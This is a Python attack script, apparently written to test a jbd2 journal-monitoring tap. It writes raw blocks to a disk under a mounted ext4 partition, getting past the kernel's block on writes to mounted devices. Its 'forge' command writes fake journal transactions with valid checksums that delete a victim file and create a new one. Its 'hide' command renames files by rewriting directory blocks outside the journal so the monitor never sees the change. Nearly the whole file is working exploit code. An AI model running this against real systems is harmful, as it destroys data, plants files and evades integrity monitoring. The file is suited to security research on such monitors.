"""Root inside a Linux computer, against the jbd2 tap of research/2026-11-29-jbd2-benchmark.

Reads the mounted ext4 filesystem through its own block device (a read-only open, which
CONFIG_BLK_DEV_WRITE_MOUNTED=n allows) and writes through the whole disk at the partition's
offset (which it also allows: only the mounted partition's device refuses writes).

    attack.py head  WHOLE PART PART_OFF
    attack.py forge WHOLE PART PART_OFF VICTIM NEWNAME
        writes, at the journal's head, a transaction with the next sequence number and every jbd2
        checksum right, in which /VICTIM is deleted and /NEWNAME created. ext4 never makes either
        change.
    attack.py hide  WHOLE PART PART_OFF DIR OLD NEW
        renames DIR/OLD to DIR/NEW by rewriting the directory's block at its home location, outside
        the journal, with its ext4 checksum right. The kernel sees the new name once its cached
        copy is dropped.

WHOLE is the whole disk (/dev/vda), PART the mounted partition (/dev/vda1), PART_OFF its byte
offset on WHOLE. Only for the tests of this folder.
"""
import mmap
import os
import random
import struct
import sys
import time

BS = 4096
JMAGIC = 0xC03B3998


def _table():
    t = []
    for i in range(256):
        c = i
        for _ in range(8):
            c = (c >> 1) ^ 0x82F63B78 if c & 1 else c >> 1
        t.append(c)
    return t


T = _table()


def raw_crc(crc, data):
    """crc32c as jbd2 and ext4 call it: the bare update, no inversion before or after."""
    for b in data:
        crc = T[(crc ^ b) & 0xFF] ^ (crc >> 8)
    return crc


assert raw_crc(0xFFFFFFFF, b"123456789") ^ 0xFFFFFFFF == 0xE3069283

le16 = lambda b, o: struct.unpack_from("<H", b, o)[0]
le32 = lambda b, o: struct.unpack_from("<I", b, o)[0]
be32 = lambda b, o: struct.unpack_from(">I", b, o)[0]


class Fs:
    def __init__(self, whole, part, part_off):
        self.rfd = os.open(part, os.O_RDONLY)
        self.wfd = os.open(whole, os.O_WRONLY | os.O_DIRECT)
        self.part_off = part_off
        sb = self.read_bytes(1024, 1024)
        assert le16(sb, 0x38) == 0xEF53
        assert 1024 << le32(sb, 0x18) == BS
        self.ipg = le32(sb, 0x28)
        self.isize = le16(sb, 0x58)
        self.incompat = le32(sb, 0x60)
        self.uuid = sb[0x68:0x78]
        self.jino = le32(sb, 0xE0)
        self.desc = le16(sb, 0xFE) if self.incompat & 0x80 else 32
        self.seed = le32(sb, 0x270) if self.incompat & 0x2000 else raw_crc(0xFFFFFFFF, self.uuid)
        self.gdt = self.read_block(le32(sb, 0x14) + 1)
        jin = self.inode(self.jino)
        self.jmap = []
        for lblk, pblk, n in sorted(self.extents(jin)):
            assert lblk == len(self.jmap)
            self.jmap += range(pblk, pblk + n)
        js = self.jblock(0)
        assert be32(js, 0) == JMAGIC and be32(js, 4) == 4
        self.jfirst, self.jmax = be32(js, 0x14), be32(js, 0x10)
        self.jincompat = be32(js, 0x28)
        assert self.jincompat & 0x10, "the forger writes checksum v3 only"
        self.j64 = bool(self.jincompat & 0x2)
        self.jseed = raw_crc(0xFFFFFFFF, js[0x30:0x40])
        self.juuid = js[0x30:0x40]

    def read_bytes(self, off, n):
        return os.pread(self.rfd, n, off)

    def read_block(self, b):
        return bytearray(self.read_bytes(b * BS, BS))

    def write_block(self, b, data):
        buf = mmap.mmap(-1, BS)
        buf.write(bytes(data))
        assert os.pwrite(self.wfd, buf, self.part_off + b * BS) == BS

    def jblock(self, pos):
        return self.read_block(self.jmap[pos])

    def iloc(self, ino):
        g, i = divmod(ino - 1, self.ipg)
        d = self.gdt[g * self.desc:(g + 1) * self.desc]
        itable = le32(d, 0x8) | ((le32(d, 0x28) << 32) if self.desc >= 64 else 0)
        return itable + (i * self.isize) // BS, (i * self.isize) % BS

    def inode(self, ino):
        b, o = self.iloc(ino)
        return self.read_block(b)[o:o + self.isize]

    def extents(self, rec):
        out = []

        def walk(node):
            assert le16(node, 0) == 0xF30A
            n, depth = le16(node, 2), le16(node, 6)
            for k in range(n):
                e = 12 + 12 * k
                if depth == 0:
                    ln = le16(node, e + 4)
                    out.append((le32(node, e), le32(node, e + 8) | le16(node, e + 6) << 32, ln if ln <= 32768 else ln - 32768))
                else:
                    walk(self.read_block(le32(node, e + 4) | le16(node, e + 8) << 32))

        walk(rec[40:100])
        return out

    def inode_csum(self, ino, rec):
        r = bytearray(rec)
        r[0x7C:0x7E] = b"\0\0"
        if self.isize > 128 and le16(r, 0x80) >= 4:
            r[0x82:0x84] = b"\0\0"
        gen = le32(r, 0x64)
        c = raw_crc(raw_crc(raw_crc(self.seed, struct.pack("<I", ino)), struct.pack("<I", gen)), bytes(r))
        r[0x7C:0x7E] = struct.pack("<H", c & 0xFFFF)
        if self.isize > 128 and le16(r, 0x80) >= 4:
            r[0x82:0x84] = struct.pack("<H", c >> 16)
        return r

    def dir_csum(self, dino, block):
        rec = self.inode(dino)
        tail = BS - 12
        assert le32(block, tail) == 0 and le16(block, tail + 4) == 12 and block[tail + 7] == 0xDE
        c = raw_crc(raw_crc(raw_crc(self.seed, struct.pack("<I", dino)), struct.pack("<I", le32(rec, 0x64))), bytes(block[:tail]))
        block[tail + 8:tail + 12] = struct.pack("<I", c)
        return block

    def lookup(self, dino, name):
        """(block, entry offset, inode) of NAME in directory DINO's blocks."""
        for lblk, pblk, n in self.extents(self.inode(dino)):
            for b in range(pblk, pblk + n):
                blk = self.read_block(b)
                for o, ino, nm, _ in entries(blk):
                    if nm == name and ino:
                        return b, o, ino
        raise KeyError(name)

    def path_ino(self, path):
        ino = 2
        for part in [p for p in path.split("/") if p]:
            ino = self.lookup(ino, part.encode())[2]
        return ino

    def head(self):
        """The journal's head and the next sequence number: after the highest commit whose
        transaction is whole, as jbd2's own recovery scan finds it."""
        best = None
        for pos in range(self.jfirst, self.jmax):
            b = self.jblock(pos)
            if be32(b, 0) == JMAGIC and be32(b, 4) == 2:
                seq = be32(b, 8)
                if best is None or (seq - best[0]) & 0xFFFFFFFF < 1 << 31:
                    best = (seq, pos)
        seq, pos = best
        nxt = pos + 1 if pos + 1 < self.jmax else self.jfirst
        return nxt, (seq + 1) & 0xFFFFFFFF

    def write_txn(self, blocks):
        """Writes one transaction at the head: a descriptor, the blocks, a commit; checksums v3."""
        pos, seq = self.head()
        desc = bytearray(BS)
        struct.pack_into(">III", desc, 0, JMAGIC, 1, seq)
        o = 12
        for i, (fsblk, data) in enumerate(blocks):
            data = bytearray(data)
            flags = 0
            if be32(data, 0) == JMAGIC:
                flags |= 1
                data[0:4] = b"\0\0\0\0"
            if i:
                flags |= 2
            if i == len(blocks) - 1:
                flags |= 8
            # The checksum is of the block as it lands in the journal, escaped.
            csum = raw_crc(raw_crc(self.jseed, struct.pack(">I", seq)), bytes(data))
            struct.pack_into(">IIII", desc, o, fsblk & 0xFFFFFFFF, flags, fsblk >> 32 if self.j64 else 0, csum)
            o += 16
            if not i:
                desc[o:o + 16] = self.juuid
                o += 16
            blocks[i] = (fsblk, data)
        c = raw_crc(self.jseed, bytes(desc[:BS - 4]) + b"\0\0\0\0")
        struct.pack_into(">I", desc, BS - 4, c)
        commit = bytearray(BS)
        struct.pack_into(">III", commit, 0, JMAGIC, 2, seq)
        now = time.time()
        struct.pack_into(">QI", commit, 0x30, int(now), int((now % 1) * 1e9))
        struct.pack_into(">I", commit, 16, raw_crc(self.jseed, bytes(commit)))
        p = pos
        out = [desc] + [d for _, d in blocks] + [commit]
        where = []
        for blk in out:
            self.write_block(self.jmap[p], blk)
            where.append(p)
            p = p + 1 if p + 1 < self.jmax else self.jfirst
        return seq, where


def entries(blk):
    o, out = 0, []
    while o + 8 <= BS:
        ino, rec, nl, ft = le32(blk, o), le16(blk, o + 4), blk[o + 6], blk[o + 7]
        if rec < 8:
            break
        out.append((o, ino, bytes(blk[o + 8:o + 8 + nl]), rec))
        o += rec
    return out


def forge(fs, victim, newname):
    vblk, voff, vino = fs.lookup(2, victim.encode())
    dirblk = fs.read_block(vblk)
    es = entries(dirblk)
    i = [e[0] for e in es].index(voff)
    prev = es[i - 1]
    # The victim's entry goes: its space joins the entry before it, as ext4 does on unlink.
    struct.pack_into("<H", dirblk, prev[0] + 4, prev[3] + es[i][3])
    # A new entry in the slack of the last real entry before the checksum tail.
    es = entries(dirblk)
    last = [e for e in es if e[1] and e[0] < BS - 12][-1]
    used = (8 + len(last[2]) + 3) & ~3
    need = (8 + len(newname) + 3) & ~3
    assert last[3] - used >= need, "no room in the directory block"
    # The new inode: the last free one of the victim's group, far from where ext4 allocates next, so
    # no later transaction of the kernel logs its inode table block.
    g = (vino - 1) // fs.ipg
    nino = None
    for k in range(fs.ipg, 0, -1):
        cand = g * fs.ipg + k
        b, o = fs.iloc(cand)
        if not any(fs.read_block(b)[o:o + 0x80]):
            nino = cand
            break
    struct.pack_into("<H", dirblk, last[0] + 4, used)
    no = last[0] + used
    struct.pack_into("<IHBB", dirblk, no, nino, last[3] - used, len(newname), 1)
    dirblk[no + 8:no + 8 + len(newname)] = newname.encode()
    fs.dir_csum(2, dirblk)
    now = int(time.time())
    vrec = bytearray(fs.inode(vino))
    struct.pack_into("<H", vrec, 0x1A, 0)        # links
    struct.pack_into("<I", vrec, 0x14, now)      # dtime
    struct.pack_into("<I", vrec, 0x4, 0)         # size
    struct.pack_into("<I", vrec, 0x6C, 0)
    struct.pack_into("<H", vrec, 0x28 + 2, 0)    # extent entries: its blocks freed
    vrec = fs.inode_csum(vino, vrec)
    nrec = bytearray(vrec)
    struct.pack_into("<HH", nrec, 0, 0o100755, 0)
    struct.pack_into("<IIIII", nrec, 0x8, now, now, now, 0, 0)  # atime ctime mtime dtime gid/links below
    struct.pack_into("<H", nrec, 0x18, 0)
    struct.pack_into("<H", nrec, 0x1A, 1)
    struct.pack_into("<I", nrec, 0x64, random.getrandbits(32))
    nrec = fs.inode_csum(nino, nrec)
    vb, voff_in = fs.iloc(vino)
    nb, noff_in = fs.iloc(nino)
    vtab = fs.read_block(vb)
    vtab[voff_in:voff_in + fs.isize] = vrec
    ntab = vtab if nb == vb else fs.read_block(nb)
    ntab[noff_in:noff_in + fs.isize] = nrec
    blocks = [(vblk, dirblk), (vb, vtab)] + ([(nb, ntab)] if nb != vb else [])
    seq, where = fs.write_txn(blocks)
    print("forged transaction %d at journal blocks %s: /%s (inode %d) deleted, /%s (inode %d) created"
          % (seq, where, victim, vino, newname, nino))


def hide(fs, d, old, new):
    assert len(old) == len(new)
    dino = fs.path_ino(d)
    b, o, ino = fs.lookup(dino, old.encode())
    blk = fs.read_block(b)
    blk[o + 8:o + 8 + len(new)] = new.encode()
    fs.dir_csum(dino, blk)
    fs.write_block(b, blk)
    print("rewrote block %d of %s at its home location: %s (inode %d) is now named %s" % (b, d, old, ino, new))


if __name__ == "__main__":
    cmd, whole, part, part_off = sys.argv[1], sys.argv[2], sys.argv[3], int(sys.argv[4])
    fs = Fs(whole, part, part_off)
    if cmd == "head":
        print("journal head %d, next sequence %d" % fs.head())
    elif cmd == "forge":
        forge(fs, sys.argv[5], sys.argv[6])
    elif cmd == "hide":
        hide(fs, sys.argv[5], sys.argv[6], sys.argv[7])
